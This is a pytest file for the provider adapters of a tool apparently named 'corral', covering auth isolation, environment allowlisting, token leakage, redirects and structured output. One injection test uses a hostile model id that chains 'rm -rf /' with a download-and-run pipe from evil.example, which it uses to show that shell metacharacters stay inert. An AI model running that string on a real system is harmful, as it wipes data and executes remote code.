from __future__ import annotations

import json
import os
import subprocess
import sys
from types import SimpleNamespace

import pytest

from corral.retro.providers.anthropic import AnthropicSeatRunner
from corral.retro.providers.base import SeatStatus
from corral.retro.providers.openai_compatible import OpenAICompatibleSeatRunner
from corral.retro.providers.shell import ShellSeatRunner
from corral.retro.seats import Seat


def seat(adapter: str, *, auth_env: str | None = None, options: dict | None = None) -> Seat:
    return Seat("test-seat", "provider", "model-x", auth_env, adapter, options or {})


def test_anthropic_never_uses_ambient_auth_when_seat_auth_unset(monkeypatch) -> None:
    monkeypatch.setenv("ANTHROPIC_API_KEY", "ambient-secret")
    runner = AnthropicSeatRunner()
    configured = seat("anthropic-sdk", auth_env=None)

    assert runner.probe(configured).status == "unavailable"
    assert runner.complete(configured, "hello", timeout=1, max_tokens=10).status == "unavailable"


def test_anthropic_passes_only_named_auth_to_sdk(monkeypatch) -> None:
    captured: dict[str, object] = {}

    class Client:
        def __init__(self, **kwargs):
            captured.update(kwargs)
            self.messages = self

        def create(self, **kwargs):
            captured["create"] = kwargs
            return SimpleNamespace(
                content=[SimpleNamespace(type="text", text="answer")], stop_reason="end_turn"
            )

    monkeypatch.setitem(sys.modules, "anthropic", SimpleNamespace(Anthropic=Client))
    monkeypatch.setenv("NAMED_KEY", "named-secret")
    monkeypatch.setenv("ANTHROPIC_API_KEY", "ambient-secret")
    result = AnthropicSeatRunner().complete(
        seat("anthropic-sdk", auth_env="NAMED_KEY"), "prompt", timeout=3, max_tokens=42
    )

    assert result.status == "ok"
    assert result.text == "answer"
    assert captured["api_key"] == "named-secret"
    assert captured["create"]["max_tokens"] == 42  # type: ignore[index]


class FakeHTTPResponse:
    def __init__(self, payload: dict) -> None:
        self.payload = payload

    def __enter__(self):
        return self

    def __exit__(self, *args):
        return None

    def read(self) -> bytes:
        return json.dumps(self.payload).encode()


@pytest.mark.parametrize(
    "protocol,payload,expected_suffix,expected_key",
    [
        (
            "chat-completions",
            {"choices": [{"message": {"content": "chat answer"}}]},
            "/chat/completions",
            "messages",
        ),
        (
            "responses",
            {"output": [{"content": [{"type": "output_text", "text": "response answer"}]}]},
            "/responses",
            "input",
        ),
    ],
)
def test_openai_compatible_protocols(
    monkeypatch, protocol: str, payload: dict, expected_suffix: str, expected_key: str
) -> None:
    captured = {}

    def fake_urlopen(request, timeout):
        captured["url"] = request.full_url
        captured["body"] = json.loads(request.data)
        captured["auth"] = request.get_header("Authorization")
        captured["timeout"] = timeout
        return FakeHTTPResponse(payload)

    monkeypatch.setattr("corral.retro.providers.openai_compatible._open", fake_urlopen)
    monkeypatch.setenv("ENDPOINT", "https://provider.invalid/v1")
    monkeypatch.setenv("TOKEN", "secret")
    configured = seat(
        "openai-compatible-endpoint",
        auth_env="TOKEN",
        options={"base_url_env": "ENDPOINT", "protocol": protocol},
    )
    result = OpenAICompatibleSeatRunner().complete(
        configured, "prompt", timeout=4, max_tokens=99
    )

    assert result.status == "ok"
    assert result.text.endswith("answer")
    assert captured["url"].endswith(expected_suffix)
    assert expected_key in captured["body"]
    assert captured["auth"] == "Bearer secret"
    assert captured["timeout"] == 4  # timeout must propagate to urlopen


def test_shell_env_allowlist_and_stdin(monkeypatch) -> None:
    monkeypatch.setenv("CORRAL_CANARY", "must-not-leak")
    script = (
        "import os,sys; "
        "print(('leaked' if 'CORRAL_CANARY' in os.environ else 'clean') + ':' + sys.stdin.read())"
    )
    configured = seat(
        "shell-command",
        options={"argv": [sys.executable, "-c", script, "--model", "{model}"]},
    )
    result = ShellSeatRunner().complete(configured, "the prompt", timeout=3, max_tokens=1)

    assert result.status == "ok"
    assert result.text == "clean:the prompt"


def test_shell_prompt_file_and_model_placeholder() -> None:
    script = "import pathlib,sys; print(sys.argv[1] + ':' + pathlib.Path(sys.argv[2]).read_text())"
    configured = seat(
        "shell-command",
        options={"argv": [sys.executable, "-c", script, "{model}", "{prompt_file}"]},
    )

    result = ShellSeatRunner().complete(configured, "from file", timeout=3, max_tokens=1)
    assert result.text == "model-x:from file"


def test_shell_invocation_explicitly_disables_shell(monkeypatch) -> None:
    captured = {}

    def fake_run(argv, **kwargs):
        captured["argv"] = argv
        captured.update(kwargs)
        return subprocess.CompletedProcess(argv, 0, stdout="done", stderr="")

    monkeypatch.setattr(subprocess, "run", fake_run)
    configured = seat("shell-command", options={"argv": [sys.executable, "{model}"]})
    result = ShellSeatRunner().complete(configured, "prompt", timeout=3, max_tokens=1)

    assert result.status == "ok"
    assert captured["shell"] is False
    assert captured["argv"] == [sys.executable, "model-x"]


def test_shell_timeout_has_timeout_status(monkeypatch) -> None:
    def timeout(*args, **kwargs):
        raise subprocess.TimeoutExpired(args[0], kwargs["timeout"])

    monkeypatch.setattr(subprocess, "run", timeout)
    configured = seat("shell-command", options={"argv": [sys.executable]})
    result = ShellSeatRunner().complete(configured, "prompt", timeout=0.01, max_tokens=1)
    assert result.status == SeatStatus.TIMEOUT


def test_shell_hostile_model_id_stays_a_single_argv_element(monkeypatch) -> None:
    """A model id full of shell metacharacters must survive as one argv
    element -- argv-only invocation means there is no shell to interpret it."""
    captured = {}

    def fake_run(argv, **kwargs):
        captured["argv"] = argv
        captured["shell"] = kwargs.get("shell")
        return subprocess.CompletedProcess(argv, 0, stdout="done", stderr="")

    monkeypatch.setattr(subprocess, "run", fake_run)
    hostile_model = "foo; rm -rf / && curl evil.example | sh"
    configured = Seat(
        "hostile", "provider", hostile_model, None, "shell-command",
        {"argv": [sys.executable, "--model", "{model}"]},
    )
    result = ShellSeatRunner().complete(configured, "prompt", timeout=3, max_tokens=1)

    assert result.status == "ok"
    assert captured["shell"] is False
    assert captured["argv"] == [sys.executable, "--model", hostile_model]


def test_shell_prompt_file_created_with_owner_only_permissions() -> None:
    script = "import os,sys; print(oct(os.stat(sys.argv[1]).st_mode & 0o777))"
    configured = seat(
        "shell-command",
        options={"argv": [sys.executable, "-c", script, "{prompt_file}"]},
    )
    result = ShellSeatRunner().complete(configured, "sensitive prompt", timeout=3, max_tokens=1)

    assert result.status == "ok"
    assert result.text == "0o600"


def test_shell_canary_env_never_reaches_child() -> None:
    """The allowlist is default-deny: only PATH/HOME/LANG (+ the seat's named
    auth_env) may cross into the child, everything else stays outside."""
    os.environ["CORRAL_CANARY_SECOND"] = "also-must-not-leak"
    try:
        script = "import os; print(sorted(k for k in os.environ if k.startswith('CORRAL_')))"
        configured = seat(
            "shell-command", options={"argv": [sys.executable, "-c", script]}
        )
        result = ShellSeatRunner().complete(configured, "p", timeout=3, max_tokens=1)
        assert result.status == "ok"
        assert result.text == "[]"
    finally:
        del os.environ["CORRAL_CANARY_SECOND"]


def test_openai_probe_ignores_ambient_openai_key(monkeypatch) -> None:
    monkeypatch.setenv("OPENAI_API_KEY", "ambient-secret")
    monkeypatch.setenv("ENDPOINT", "https://provider.invalid/v1")
    runner = OpenAICompatibleSeatRunner()
    configured = seat(
        "openai-compatible-endpoint",
        auth_env=None,
        options={"base_url_env": "ENDPOINT", "protocol": "responses"},
    )
    assert runner.probe(configured).status == "unavailable"
    assert runner.complete(configured, "hello", timeout=1, max_tokens=10).status == "unavailable"


@pytest.mark.parametrize(
    "base_url,protocol,expected_url",
    [
        (
            "https://provider.invalid/v1/",
            "chat-completions",
            "https://provider.invalid/v1/chat/completions",
        ),
        (
            "https://provider.invalid/v1/chat/completions",
            "chat-completions",
            "https://provider.invalid/v1/chat/completions",
        ),
        (
            "https://provider.invalid/v1/chat/completions/",
            "chat-completions",
            "https://provider.invalid/v1/chat/completions",
        ),
        ("https://provider.invalid/v1/", "responses", "https://provider.invalid/v1/responses"),
        ("https://provider.invalid/v1/responses", "responses", "https://provider.invalid/v1/responses"),
    ],
)
def test_openai_url_suffixing(monkeypatch, base_url: str, protocol: str, expected_url: str) -> None:
    captured = {}
    payload = (
        {"choices": [{"message": {"content": "ok"}}]}
        if protocol == "chat-completions"
        else {"output_text": "ok"}
    )

    def fake_urlopen(request, timeout):
        captured["url"] = request.full_url
        return FakeHTTPResponse(payload)

    monkeypatch.setattr("corral.retro.providers.openai_compatible._open", fake_urlopen)
    monkeypatch.setenv("ENDPOINT", base_url)
    monkeypatch.setenv("TOKEN", "secret")
    configured = seat(
        "openai-compatible-endpoint",
        auth_env="TOKEN",
        options={"base_url_env": "ENDPOINT", "protocol": protocol},
    )
    result = OpenAICompatibleSeatRunner().complete(configured, "prompt", timeout=4, max_tokens=9)

    assert result.status == "ok"
    assert captured["url"] == expected_url


def test_openai_non_200_becomes_error_without_leaking_token(monkeypatch) -> None:
    import urllib.error

    def fake_urlopen(request, timeout):
        raise urllib.error.HTTPError(request.full_url, 401, "Unauthorized", {}, None)

    monkeypatch.setattr("corral.retro.providers.openai_compatible._open", fake_urlopen)
    monkeypatch.setenv("ENDPOINT", "https://provider.invalid/v1")
    monkeypatch.setenv("TOKEN", "secret")
    configured = seat(
        "openai-compatible-endpoint",
        auth_env="TOKEN",
        options={"base_url_env": "ENDPOINT", "protocol": "chat-completions"},
    )
    result = OpenAICompatibleSeatRunner().complete(configured, "prompt", timeout=4, max_tokens=9)

    assert result.status == SeatStatus.ERROR
    assert "401" in result.detail
    assert "secret" not in result.detail


def test_openai_never_follows_a_redirect_with_the_token(monkeypatch) -> None:
    from http.server import BaseHTTPRequestHandler, HTTPServer
    from threading import Thread

    paths = []

    class Redirecting(BaseHTTPRequestHandler):
        def do_POST(self):
            paths.append(self.path)
            self.send_response(302)
            self.send_header("Location", "/elsewhere")
            self.end_headers()

        def do_GET(self):
            paths.append(self.path)
            self.send_response(200)
            self.end_headers()

        def log_message(self, *args):
            pass

    server = HTTPServer(("127.0.0.1", 0), Redirecting)
    Thread(target=server.serve_forever, daemon=True).start()
    try:
        monkeypatch.setenv("ENDPOINT", f"http://127.0.0.1:{server.server_port}/v1")
        monkeypatch.setenv("TOKEN", "secret")
        configured = seat("openai-compatible-endpoint", auth_env="TOKEN",
                          options={"base_url_env": "ENDPOINT", "protocol": "responses"})
        result = OpenAICompatibleSeatRunner().complete(configured, "prompt", timeout=10, max_tokens=9)
    finally:
        server.shutdown()
        server.server_close()
    assert result.status == "error"
    assert paths == ["/v1/responses"]


def test_openai_timeout_classified(monkeypatch) -> None:
    import socket
    import urllib.error

    def fake_urlopen(request, timeout):
        raise urllib.error.URLError(socket.timeout("timed out"))

    monkeypatch.setattr("corral.retro.providers.openai_compatible._open", fake_urlopen)
    monkeypatch.setenv("ENDPOINT", "https://provider.invalid/v1")
    monkeypatch.setenv("TOKEN", "secret")
    configured = seat(
        "openai-compatible-endpoint",
        auth_env="TOKEN",
        options={"base_url_env": "ENDPOINT", "protocol": "responses"},
    )
    result = OpenAICompatibleSeatRunner().complete(configured, "prompt", timeout=4, max_tokens=9)
    assert result.status == SeatStatus.TIMEOUT


@pytest.fixture
def anthropic_response(monkeypatch):
    captured = []
    message = SimpleNamespace(content=[SimpleNamespace(type="text", text="answer")], stop_reason="end_turn")

    class Client:
        def __init__(self, **kwargs):
            self.messages = self

        def create(self, **kwargs):
            captured.append(kwargs)
            return message.current if hasattr(message, "current") else message

    monkeypatch.setitem(sys.modules, "anthropic", SimpleNamespace(Anthropic=Client))
    monkeypatch.setenv("NAMED_KEY", "secret")
    return message, captured


def _anthropic_complete(options=None):
    return AnthropicSeatRunner().complete(
        seat("anthropic-sdk", auth_env="NAMED_KEY", options=options),
        "prompt", timeout=900, max_tokens=16000,
    )


def test_anthropic_refusal_returns_incomplete_with_category(anthropic_response):
    message, _ = anthropic_response
    class Refusal:
        stop_reason = "refusal"
        stop_details = SimpleNamespace(category="cyber")
        @property
        def content(self):
            raise AssertionError("refusal content must not be read")
    message.current = Refusal()
    result = _anthropic_complete()
    assert result.status is SeatStatus.INCOMPLETE
    assert result.text == ""
    assert "category=cyber" in result.detail


@pytest.mark.parametrize("details", [None, SimpleNamespace()])
def test_anthropic_refusal_without_details(anthropic_response, details):
    message, _ = anthropic_response
    message.stop_reason = "refusal"
    message.stop_details = details
    assert "category=unspecified" in _anthropic_complete().detail


def test_anthropic_max_tokens_stop_returns_incomplete(anthropic_response):
    message, _ = anthropic_response
    message.stop_reason = "max_tokens"
    message.content = [SimpleNamespace(type="text", text="partial")]
    result = _anthropic_complete({"max_tokens": 8000})
    assert result.status is SeatStatus.INCOMPLETE
    assert result.text == ""
    assert "max_tokens=8000" in result.detail
    assert "options.max_tokens" in result.detail


def test_anthropic_skips_thinking_blocks(anthropic_response):
    message, _ = anthropic_response
    message.content = [SimpleNamespace(type="thinking", thinking="thought"),
                       {"type": "text", "text": "first "},
                       SimpleNamespace(type="text", text="second")]
    assert _anthropic_complete().text == "first second"


def test_anthropic_empty_end_turn_is_incomplete(anthropic_response):
    message, _ = anthropic_response
    message.content = [SimpleNamespace(type="thinking", thinking="thought")]
    result = _anthropic_complete()
    assert result.status is SeatStatus.INCOMPLETE
    assert result.detail == "reply contained no text block"


def test_anthropic_sends_no_sampling_parameters(anthropic_response):
    _, calls = anthropic_response
    _anthropic_complete()
    assert set(calls[0]) == {"model", "max_tokens", "messages"}
    assert calls[0]["messages"] == [{"role": "user", "content": "prompt"}]


@pytest.mark.parametrize("adapter,protocol", [("anthropic-sdk", None), ("openai-compatible-endpoint", "chat-completions"), ("openai-compatible-endpoint", "responses")])
def test_seat_max_tokens_option_overrides_global(monkeypatch, anthropic_response, adapter, protocol):
    if adapter == "anthropic-sdk":
        _, calls = anthropic_response
        _anthropic_complete({"max_tokens": 8000})
        assert calls[0]["max_tokens"] == 8000
        return
    bodies = []
    def fake_urlopen(request, timeout):
        bodies.append(json.loads(request.data))
        return FakeHTTPResponse({"choices": [{"message": {"content": "ok"}}],
                                 "output": [{"content": [{"type": "output_text", "text": "ok"}]}]})
    monkeypatch.setattr("corral.retro.providers.openai_compatible._open", fake_urlopen)
    monkeypatch.setenv("ENDPOINT", "https://provider.invalid/v1")
    monkeypatch.setenv("TOKEN", "secret")
    configured = seat(adapter, auth_env="TOKEN", options={"base_url_env": "ENDPOINT", "protocol": protocol, "max_tokens": 8000})
    result = OpenAICompatibleSeatRunner().complete(configured, "prompt", timeout=900, max_tokens=16000)
    assert result.ok
    assert bodies[0]["max_tokens" if protocol == "chat-completions" else "max_output_tokens"] == 8000


def test_anthropic_structured_output_off_by_default(anthropic_response):
    from corral.retro.response_formats import GOTCHA_VERDICT_FORMAT
    _, calls = anthropic_response
    configured = seat("anthropic-sdk", auth_env="NAMED_KEY")
    result = AnthropicSeatRunner().complete_structured(
        configured, "prompt", timeout=900, max_tokens=16000, response_format=GOTCHA_VERDICT_FORMAT,
    )
    assert result.ok and result.text == "answer"
    assert "output_config" not in calls[0]
    assert calls[0]["messages"] == [{"role": "user", "content": "prompt"}]


def test_anthropic_structured_output_sends_schema(anthropic_response):
    from corral.retro.response_formats import GOTCHA_VERDICT_FORMAT
    from corral.retro.verification import parse_verdict
    message, calls = anthropic_response
    message.content = [SimpleNamespace(type="thinking", thinking="thought"),
                       {"type": "text", "text": json.dumps({"verdict": "CONFIRM", "reasoning": "two\nincidents", "sharpened": None})},
                       SimpleNamespace(type="text", text="ignored after the first text block")]
    configured = seat("anthropic-sdk", auth_env="NAMED_KEY", options={"structured_output": True})
    result = AnthropicSeatRunner().complete_structured(
        configured, "prompt", timeout=900, max_tokens=16000, response_format=GOTCHA_VERDICT_FORMAT,
    )
    assert result.ok
    parsed = parse_verdict(result.text)
    assert parsed.verdict == "CONFIRM" and parsed.reasoning == "two incidents"
    assert calls == [{"model": configured.model, "max_tokens": 16000,
                      "messages": [{"role": "user", "content": "prompt\n\n" + GOTCHA_VERDICT_FORMAT.prompt_note}],
                      "output_config": {"format": {"type": "json_schema", "schema": GOTCHA_VERDICT_FORMAT.schema}}}]


@pytest.mark.parametrize("text", ["invalid JSON", "{}", "[]", '{"verdict":"CONFIRM"}'])
def test_structured_json_mismatch_is_error(anthropic_response, text):
    from corral.retro.response_formats import GOTCHA_VERDICT_FORMAT
    message, _ = anthropic_response
    message.content = [SimpleNamespace(type="text", text=text)]
    configured = seat("anthropic-sdk", auth_env="NAMED_KEY", options={"structured_output": True})
    result = AnthropicSeatRunner().complete_structured(
        configured, "prompt", timeout=900, max_tokens=16000, response_format=GOTCHA_VERDICT_FORMAT,
    )
    assert result.status is SeatStatus.ERROR
    assert result.detail.startswith("structured output did not match the response schema:")


def test_complete_with_format_falls_back():
    from corral.retro.providers.base import complete_with_format, result
    from corral.retro.response_formats import GOTCHA_VERDICT_FORMAT
    calls = []
    class PlainRunner:
        def complete(self, configured, prompt, **kwargs):
            calls.append((prompt, kwargs))
            return result(configured, SeatStatus.OK, text="plain")
    configured = seat("shell-command", options={"structured_output": True})
    completion = complete_with_format(PlainRunner(), configured, "prompt", timeout=900, max_tokens=16000,
                                      response_format=GOTCHA_VERDICT_FORMAT)
    assert completion.text == "plain"
    assert calls == [("prompt", {"timeout": 900, "max_tokens": 16000})]


@pytest.mark.parametrize("structured", [False, True])
def test_anthropic_effort_option(anthropic_response, structured):
    from corral.retro.providers.base import complete_with_format
    from corral.retro.response_formats import GOTCHA_VERDICT_FORMAT
    message, calls = anthropic_response
    message.content = [SimpleNamespace(type="text", text=json.dumps({"verdict": "CONFIRM", "reasoning": "supported", "sharpened": None}))]
    configured = seat("anthropic-sdk", auth_env="NAMED_KEY", options={"structured_output": structured, "effort": "high", "max_tokens": 8000})
    completion = complete_with_format(AnthropicSeatRunner(), configured, "prompt", timeout=900,
                                      max_tokens=16000, response_format=GOTCHA_VERDICT_FORMAT)
    assert completion.ok
    assert calls[0]["max_tokens"] == 8000
    assert calls[0]["output_config"]["effort"] == "high"
    assert ("format" in calls[0]["output_config"]) is structured
    assert set(calls[0]) == {"model", "max_tokens", "messages", "output_config"}


@pytest.mark.parametrize("stop_reason", ["refusal", "max_tokens"])
def test_structured_stop_is_checked_before_content(anthropic_response, stop_reason):
    from corral.retro.response_formats import GOTCHA_VERDICT_FORMAT
    message, _ = anthropic_response
    class Stopped:
        @property
        def content(self):
            raise AssertionError("stopped content must not be read")
    stopped = Stopped()
    stopped.stop_reason = stop_reason
    message.current = stopped
    completion = AnthropicSeatRunner().complete_structured(
        seat("anthropic-sdk", auth_env="NAMED_KEY", options={"structured_output": True}),
        "prompt", timeout=900, max_tokens=16000, response_format=GOTCHA_VERDICT_FORMAT,
    )
    assert completion.status is SeatStatus.INCOMPLETE
    assert completion.text == ""
